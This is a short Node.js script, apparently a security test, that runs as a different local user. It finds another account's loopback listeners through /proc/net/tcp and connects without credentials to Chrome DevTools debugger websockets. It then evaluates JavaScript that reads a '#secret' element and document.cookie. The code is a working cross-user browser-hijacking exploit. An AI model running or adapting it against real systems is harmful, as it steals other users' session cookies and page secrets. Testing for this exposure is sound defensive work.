// Runs as an account other than the one that launched the browser.
// Discovers that account's loopback listeners from the process table and
// speaks DevTools with no credential.
const fs = require('fs')

const uid = Number(process.argv[2])
const marker = process.argv[3]

const listeningLoopbackPorts = () => {
  const text = fs.readFileSync('/proc/net/tcp', 'utf8')
  const ports = []

  for (const line of text.split('\n').slice(1)) {
    const parts = line.trim().split(/\s+/)

    if (parts.length < 8) {
      continue
    }

    const local = parts[1]
    const state = parts[3]
    const socketUid = Number(parts[7])

    if (state !== '0A' || socketUid !== uid) {
      continue
    }

    const [ip, portHex] = local.split(':')

    if (ip !== '0100007F') {
      continue
    }

    ports.push(Number.parseInt(portHex, 16))
  }

  return ports
}

const readJson = async (url) => {
  const response = await fetch(url, { signal: AbortSignal.timeout(1000) })

  if (!response.ok) {
    return null
  }

  return response.json()
}

const websocketUrls = (version, list) => {
  const urls = []

  if (version && typeof version.webSocketDebuggerUrl === 'string') {
    urls.push(version.webSocketDebuggerUrl)
  }

  if (Array.isArray(list)) {
    for (const target of list) {
      if (target && typeof target.webSocketDebuggerUrl === 'string') {
        urls.push(target.webSocketDebuggerUrl)
      }
    }
  }

  return urls
}

const evaluate = (wsUrl) => {
  return new Promise((resolve) => {
    let ws

    const finish = (value) => {
      try {
        ws.close()
      } catch {
        // already closed
      }

      resolve(value)
    }

    const timer = setTimeout(() => finish(''), 4000)

    try {
      ws = new WebSocket(wsUrl)
    } catch {
      clearTimeout(timer)
      resolve('')

      return
    }

    ws.addEventListener('error', () => {
      clearTimeout(timer)
      finish('')
    })

    ws.addEventListener('open', () => {
      ws.send(JSON.stringify({
        id: 1,
        method: 'Runtime.evaluate',
        params: {
          expression: '(() => { try { const el = document.querySelector("#secret"); return JSON.stringify({ text: el ? el.textContent : "", cookie: document.cookie }) } catch (e) { return "ERR:" + (e && e.name) } })()',
          returnByValue: true,
        },
      }))
    })

    ws.addEventListener('message', (event) => {
      clearTimeout(timer)
      finish(String(event.data))
    })
  })
}

const main = async () => {
  const ports = listeningLoopbackPorts()
  const snippets = []
  let sawMarker = false

  for (const port of ports) {
    let version
    let list

    try {
      version = await readJson(`http://127.0.0.1:${port}/json/version`)
      list = await readJson(`http://127.0.0.1:${port}/json/list`)
    } catch {
      continue
    }

    for (const wsUrl of websocketUrls(version, list)) {
      const snippet = await evaluate(wsUrl)

      snippets.push(snippet)

      if (snippet.includes(marker)) {
        sawMarker = true
      }
    }
  }

  process.stdout.write(JSON.stringify({ sawMarker, ports, snippets }) + '\n')
}

main().catch((err) => {
  process.stdout.write(JSON.stringify({ sawMarker: false, error: String(err && err.stack ? err.stack : err) }) + '\n')
  process.exit(1)
})
